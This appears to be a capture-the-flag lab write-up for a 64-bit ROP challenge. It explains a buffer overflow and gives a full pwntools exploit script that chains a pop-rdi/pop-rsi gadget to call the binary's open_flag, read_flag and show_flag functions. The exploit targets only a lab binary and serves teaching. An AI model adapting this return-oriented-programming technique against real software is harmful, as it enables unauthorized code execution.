## Description
We have a buffer overflow in start function. No PIE so we can use the functions `open_flag`, `read_flag`, `show_flag`. 

`open_flag` requires rdi set to `0xdeadbeef`

`read_flag` requires rdi set to `0x1234567` and rsi set to `0x89abcdef`.

We have a `pop rdi; nop; pop rsi; ret;` gadget, which we can use to set arguments both times, allowing us to pass the checks and get the flag. 

## Exploit

```python
#!/usr/bin/env python3

from pwn import * 
import os, sys

BIN = '/home/lab06/rop-64/target'
SCRIPT = """
b *main 
init-pwndbg
c
"""
DEBUG = '-d' in sys.argv

elf = ELF(BIN)
funcs = ['open_flag', 'read_flag', 'show_flag']
o = elf.functions[funcs[0]]
r = elf.functions[funcs[1]]
w = elf.functions[funcs[2]]

pop_rdi_rsi_ret = p64(0x4011c6)

def launch(): 
    if DEBUG: 
        p = gdb.debug(ARGV, env=ENV, gdbscript=SCRIPT)
    else: 
        p = process(ARGV, env=ENV)

    return p 

ENV = {}
ARGV = [BIN]

payload = b''
payload += cyclic(40)

payload += pop_rdi_rsi_ret
payload += p64(0xdeadbeef)
payload += p64(0)
payload += p64(o.address) 


payload += pop_rdi_rsi_ret
payload += p64(0x1234567)  # rdi 
payload += p64(0x89abcdef) # rsi 
payload += p64(r.address)
payload += p64(w.address)

io = launch()
io.sendline(payload)
io.interactive()
```
